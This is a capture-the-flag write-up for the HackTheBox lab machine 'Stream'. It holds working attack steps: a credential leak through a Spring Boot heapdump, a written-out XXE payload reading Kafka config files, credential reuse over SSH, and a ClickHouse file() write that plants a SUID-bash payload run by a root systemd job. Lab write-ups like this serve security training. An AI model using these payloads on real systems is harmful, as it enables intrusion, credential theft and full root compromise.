---
title: "HackTheBox — Stream"
machine: "Stream"
image: /machines/stream.png
platform: "HackTheBox"
difficulty: "Medium"
os: "Linux (Ubuntu 24.04)"
season: "Season 12"
points: 30
date: "2026-10-10"
tags: ["linux", "spring-boot", "xxe", "clickhouse", "kafka", "kopia", "systemd", "privilege-escalation"]
summary: "An airport AIDX stack: a Spring Boot heap dump leaks ClickHouse creds, an XXE in the XML ingest path reads more credentials, a Kopia backup repo coughs up the ClickHouse default password, and a root DLQ-draining service runs a Python file you can overwrite via ClickHouse's file() — root."
repo: "https://github.com/giuskywalkerxyz/htb-writeups-retired/tree/main/Stream"
downloads:
  - label: "Stream — checklist & payloads"
    description: "Full AIDX XXE XML, ClickHouse root payload, DLQ trigger script and command checklist."
    filename: "stream-scripts.zip"
    url: "/writeups/stream/stream-scripts.zip"
    size: 3085
    files:
      - "stream-scripts/README.md"
      - "stream-scripts/root_payload.sql"
      - "stream-scripts/trigger_dlq.sh"
      - "stream-scripts/xxe.xml"
---

## Overview

```
Spring Boot /actuator heapdump → ClickHouse creds (svc_events) →
XXE via AIDX XML (ingest → Kafka → ClickHouse) reads server.properties →
Kafka/SSH creds (svc_infra) → SSH + su martin_cole → user →
Kopia restore of logs → ClickHouse default password → INSERT INTO FUNCTION file() →
root systemd aidx-dlq-drainer executes it from the DLQ → root
```

An airport data-exchange (AIDX) stack. A leaked Spring Boot heap dump gives a ClickHouse
service account; an XXE in the XML ingest path reads Kafka's config for more credentials; a
Kopia backup repo coughs up the ClickHouse `default` password; and a root DLQ-draining service
runs a Python "formatter" you can overwrite via ClickHouse's `file()` function.

## 1. Recon

`22` SSH · `80` nginx 1.24 (routes to the `api` vhost) · `8081` Uvicorn (AIDX ingest).
Vhosts: `api.htb-airport.htb`, `db.htb-airport.htb` (engagement instance `10.129.140.195`). Reach
them without touching `/etc/hosts` by sending `Host:` or `curl --resolve`:

```bash
curl -s http://10.129.140.195/ -H 'Host: api.htb-airport.htb'
curl -s http://10.129.140.195/ -H 'Host: db.htb-airport.htb'
curl -s http://10.129.140.195:8081/openapi.json | python3 -m json.tool
```

## 2. Foothold — Spring Boot heap dump

- `GET http://api.htb-airport.htb/actuator` exposes **`heapdump`**.
- `curl .../actuator/heapdump -o heapdump` (~49 MB) → `strings heapdump | grep -i SVC_EVENTS`.
- The HikariCP `DataSourceConfig` holds the plaintext user `svc_events` and its password.
  > Credentials are **per-instance** — pull them from your own dump, don't reuse a writeup's.

## 3. XXE — AIDX ingest → ClickHouse

- `POST /feeds/aidx` (8081) accepts XML; ingest only checks that the 4 required elements are
  present and that it "is XML", then forwards to the Kafka topic `aidx.flightleg.raw.v1`.
- A downstream parser (XXE-vulnerable) parses it into `partner_feed.flightleg_json` (field `airline`).

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///opt/kafka_2.13-4.3.1/config/server.properties">]>
<IATA_AIDX_FlightLegNotifRQ xmlns="http://www.iata.org/IATA/2007/00"
  Version="22.1" TimeStamp="2026-08-20T09:12:00Z" TransactionIdentifier="xxe-1">
  <Originator Code="XX"/>
  <FlightLeg>
    <LegIdentifier>
      <Airline>&xxe;</Airline>
      <FlightNumber>1</FlightNumber>
      <DepartureAirport>A</DepartureAirport>
      <ArrivalAirport>B</ArrivalAirport>
      <OriginDate>2026-01-01</OriginDate>
    </LegIdentifier>
    <LegData><RemarkFreeText>&xxe;</RemarkFreeText></LegData>
  </FlightLeg>
</IATA_AIDX_FlightLegNotifRQ>
```

Send it and read the expanded entity back from ClickHouse as `svc_events`:

```bash
curl -s -X POST http://10.129.140.195:8081/feeds/aidx \
  -H 'Content-Type: application/xml' --data-binary @/tmp/xxe.xml

CH='http://10.129.140.195:8123/?user=svc_events&password=<svc_events_password>'
curl -s "$CH" --data-binary \
  "SELECT event FROM partner_feed.flightleg_json WHERE transaction_id='xxe-1' FORMAT Vertical"
```

`server.properties` yields
`listener.name.sasl_plaintext.plain.sasl.jaas.config ... user_svc_infra="<password>"`.

## 4. Lateral movement — svc-infra → martin_cole

- `sshpass -p '<svc_infra_password>' ssh svc-infra@10.129.140.195` (Kafka password reused for SSH).
- `su martin_cole` (needs a pty) with the static password **`tinkerbell`** → **user flag**
  (`cat /home/martin_cole/user.txt`).
- Direct SSH as `martin_cole:tinkerbell` works too.

## 5. Privilege escalation — Kopia → ClickHouse default → file() → systemd (DLQ)

- `~/backups` is an already-connected **Kopia** repo. `kopia snapshot list --all` → a `ch-logs` snapshot.
- `kopia snapshot restore <snapshotID> /tmp/restore` → `clickhouse-server.err.log` contains an
  `ALTER USER default IDENTIFIED BY '<password>'` line (logged as a syntax error; the password is that token).
  The credential is per-instance; extract it from your own restored log (`grep -rniE 'ALTER USER default|clickhouse' /tmp/restore/`).
- The ClickHouse `default` user (127.0.0.1:8123) has the **FILE** grant.
- A root service `aidx-dlq-drainer.timer` (every 2 min) runs `dlq_drainer.py`, which for each DLQ
  message runs `python3 /var/lib/clickhouse/user_files/aidx_quarantine.py` **as root**.
- Overwrite that formatter via ClickHouse:
  ```sql
  SET engine_file_truncate_on_insert = 1;
  INSERT INTO FUNCTION file('/var/lib/clickhouse/user_files/aidx_quarantine.py','LineAsString')
  SELECT 'import os; os.system("cp /bin/bash /tmp/rb && chmod 6755 /tmp/rb")';
  ```
- **Trigger the DLQ**: send the ingest an XML that passes the light check (has the 4 elements and
  "is XML") but **fails the real parser** (malformed — e.g. an undefined entity, a mismatched tag,
  or an unclosed root). It lands in `aidx.flightleg.dlq.v1` as `malformed_xml`; alternatively, from
  the box, produce directly with the unauthenticated Kafka listener:

  ```bash
  echo 'trigger' | /opt/kafka_2.13-4.3.1/bin/kafka-console-producer.sh \
    --bootstrap-server 127.0.0.1:9092 --topic aidx.flightleg.dlq.v1
  ```

  On the next timer tick the root drainer runs the formatter → `/tmp/rb` SUID bash →
  `/tmp/rb -p -c 'id; cat /root/root.txt'` → **root flag** (~10 s).

> The exact per-instance flag strings for this retired box were not stored in the local notes.

## Lessons

- Spring Boot `/actuator/heapdump` is a credential goldmine — always check it.
- A permissive ingest ("is it XML?") in front of a real XXE-prone parser is exploitable even when ingest itself looks safe.
- Backup repos (Kopia/restic/borg) often restore secrets the live box has rotated away.
- `INSERT INTO FUNCTION file()` with the FILE grant writes arbitrary files; chain it with any root job that executes what you wrote.

## References

- securitywalay.com writeup (chain reference).
